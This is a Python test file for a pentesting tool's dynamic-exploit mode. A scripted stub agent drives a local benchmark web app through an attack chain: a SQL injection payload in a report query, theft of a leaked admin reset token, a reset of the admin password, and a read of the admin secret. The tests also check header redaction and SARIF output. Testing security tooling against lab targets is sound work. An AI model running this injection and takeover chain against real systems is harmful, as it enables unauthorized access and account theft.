"""Deterministic tests for `frame exploit --dynamic` (frame/sil/proof_dynamic.py).

No model and no external network: a loopback lab target (the dynamic-exploitation benchmark's
ReportDesk app) is driven by a scripted StubClient that plays the adaptive agent. These tests
pin the driver, the oracle (external, never the model's claim), the chain capture and
redaction, and that a confirmed chain serializes as an `exploit_chain` finding at
`runtime-confirmed` with SARIF webRequest/webResponse steps.
"""

from __future__ import annotations

import importlib.util
import json
import re
import time
from pathlib import Path
from typing import Any, Dict, List, Optional

import pytest

from frame.sil.proof_dynamic import run_dynamic_exploit
from frame.sil.scanner import ScanResult, Severity, Vulnerability
from frame.sil.translator import VulnType

_APP = Path(__file__).resolve().parents[1] / "benchmarks" / "pentesting" / "dynamic" / "app.py"


def _load_lab():
    import sys
    name = "_reportdesk_app"
    if name in sys.modules:
        return sys.modules[name]
    spec = importlib.util.spec_from_file_location(name, _APP)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod            # dataclass decorator resolves cls.__module__ here
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


class _StubBase:
    """Minimal client shape run_agent expects."""

    def __init__(self) -> None:
        self.stats = {"prompt_tokens": 0, "cached_tokens": 0, "completion_tokens": 0}
        self.last_call: Dict[str, Any] = {}
        self.server_compacts = False

    def context_window(self) -> Optional[int]:
        return None

    @staticmethod
    def _last_body(messages: List[Dict[str, Any]]) -> Optional[dict]:
        for m in reversed(messages):
            if m.get("role") == "tool":
                mobj = re.search(r"\{.*\}", m.get("content", ""), re.S)
                if mobj:
                    try:
                        return json.loads(mobj.group(0))
                    except ValueError:
                        return None
                return None
        return None

    def _call(self, method: str, path: str, *, headers: Optional[dict] = None,
              body: Optional[dict] = None, intent: str = "") -> Dict[str, Any]:
        args: Dict[str, Any] = {"method": method, "path": path, "intent": intent}
        if headers:
            args["headers"] = headers
        if body is not None:
            args["json_body"] = body
        return {"role": "assistant", "content": "", "tool_calls": [{
            "id": f"c{int(time.time() * 1e6) % 100000}", "type": "function",
            "function": {"name": "http_request", "arguments": json.dumps(args)}}]}


class CanonicalStub(_StubBase):
    """Solves the canonical ReportDesk shape, reading each response to drive the next step."""

    def __init__(self) -> None:
        super().__init__()
        self.phase = "index"
        self.bearer = ""
        self.token = ""

    def chat_raw(self, messages, tools) -> Dict[str, Any]:
        body = self._last_body(messages)
        if self.phase == "index":
            self.phase = "login"
            return self._call("GET", "/", intent="discover routes")
        if self.phase == "login":
            self.phase = "dump"
            return self._call("POST", "/api/login",
                              body={"user": "attacker", "password": "pw"}, intent="register")
        if self.phase == "dump":
            self.bearer = (body or {}).get("bearer", "")
            self.phase = "reset"
            return self._call("GET", "/api/report?id=1' OR '1'='1",
                              headers={"Authorization": f"Bearer {self.bearer}"},
                              intent="injectable report read")
        if self.phase == "reset":
            admin = next((r for r in (body or {}).get("rows", []) if r.get("admin")), None)
            self.token = (admin or {}).get("reset_token", "")
            self.phase = "admin-login"
            return self._call("POST", "/api/reset",
                              body={"token": self.token, "new_password": "pwned123"},
                              intent="reset admin password with leaked token")
        if self.phase == "admin-login":
            self.phase = "secret"
            return self._call("POST", "/api/login",
                              body={"user": "root", "password": "pwned123"},
                              intent="log in as admin")
        if self.phase == "secret":
            self.phase = "done"
            return self._call("GET", "/admin/secret",
                              headers={"Authorization": f"Bearer {(body or {}).get('bearer','')}"},
                              intent="read admin secret")
        return {"role": "assistant", "content": "done", "tool_calls": []}


class StuckStub(_StubBase):
    """Only ever probes the index; never reaches the goal."""

    def chat_raw(self, messages, tools) -> Dict[str, Any]:
        return self._call("GET", "/", intent="probe")


def test_dynamic_chain_confirmed_and_oracle_external():
    lab = _load_lab()
    with lab.LabServer(0) as srv:   # canonical shape
        res = run_dynamic_exploit(srv.base_url, None, CanonicalStub(),
                                  goal="read the admin secret",
                                  success_contains="FLAG{", max_steps=20)
        assert res.solved is True
        assert srv.goal_reached() is True           # the server's own oracle agrees
    assert res.chain, "a confirmed run must record the chain"
    assert res.chain[-1]["confirms"] is True
    # Steps are ordered 1..n and self-labelled with intents.
    assert [s["order"] for s in res.chain] == list(range(1, len(res.chain) + 1))
    assert any("report" in s["intent"] or "injectable" in s["intent"] for s in res.chain)
    # The final step read /admin/secret and saw 200.
    assert res.chain[-1]["url"].endswith("/admin/secret")
    assert res.chain[-1]["status"] == 200


def test_oracle_is_not_the_models_claim():
    lab = _load_lab()
    with lab.LabServer(0) as srv:
        res = run_dynamic_exploit(srv.base_url, None, StuckStub(),
                                  goal="read the admin secret",
                                  success_contains="FLAG{", max_steps=6)
        assert res.solved is False
        assert srv.goal_reached() is False


def test_authorization_header_is_redacted_in_chain():
    lab = _load_lab()
    with lab.LabServer(0) as srv:
        res = run_dynamic_exploit(srv.base_url, None, CanonicalStub(),
                                  goal="read the admin secret",
                                  success_contains="FLAG{", max_steps=20)
    joined = json.dumps(res.chain)
    assert "<redacted>" in joined, "Authorization header should be redacted"
    # No raw bearer token value should survive in a request excerpt.
    for st in res.chain:
        assert "Bearer " not in st["request_excerpt"] or "<redacted>" in st["request_excerpt"]


def _chain_vuln(chain):
    return Vulnerability(
        type=VulnType.EXPLOIT_CHAIN, severity=Severity.CRITICAL,
        location=chain[-1]["url"] if chain else "http://t", line=0, column=0,
        description="confirmed chain", procedure="<dynamic-exploit>",
        evidence="runtime-confirmed", cwe_id="CWE-840",
        proof={"family": "dynamic-chain", "confirmed": True, "steps": len(chain)},
        chain=chain)


def test_exploit_chain_finding_serializes_to_dict():
    lab = _load_lab()
    with lab.LabServer(0) as srv:
        res = run_dynamic_exploit(srv.base_url, None, CanonicalStub(),
                                  goal="g", success_contains="FLAG{", max_steps=20)
    d = _chain_vuln(res.chain).to_dict()
    assert d["type"] == "exploit_chain"
    assert d["evidence"] == "runtime-confirmed"
    assert d["category"] == "access-control"
    assert d["chain"] and d["chain"][-1]["confirms"] is True
    assert d["proof"]["family"] == "dynamic-chain"


def test_exploit_chain_renders_sarif_webrequests():
    lab = _load_lab()
    with lab.LabServer(0) as srv:
        res = run_dynamic_exploit(srv.base_url, None, CanonicalStub(),
                                  goal="g", success_contains="FLAG{", max_steps=20)
    sarif = ScanResult("dynamic", [_chain_vuln(res.chain)]).to_sarif()
    results = sarif["runs"][0]["results"]
    assert results, "expected a SARIF result"
    flows = results[0]["codeFlows"][0]["threadFlows"][0]["locations"]
    assert len(flows) == len(res.chain)
    assert all("webRequest" in loc and "webResponse" in loc for loc in flows)
    assert flows[-1]["webRequest"]["target"].endswith("/admin/secret")
    assert flows[-1]["webResponse"]["statusCode"] == 200


if __name__ == "__main__":
    pytest.main([__file__, "-v"])
